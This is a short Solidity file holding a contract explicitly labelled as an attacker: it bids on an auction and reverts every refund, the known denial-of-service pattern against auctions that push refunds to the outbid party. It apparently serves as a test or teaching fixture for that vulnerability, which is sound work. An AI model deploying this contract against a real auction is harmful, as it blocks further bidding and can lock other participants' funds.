// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

interface IAuction {
    function bid() external payable;
}

/// Attacker contract: places a bid, then refuses every refund.
contract RevertingBidder {
    function attack(IAuction a) external payable {
        a.bid{value: msg.value}();
    }

    receive() external payable {
        revert("no refunds");
    }
}
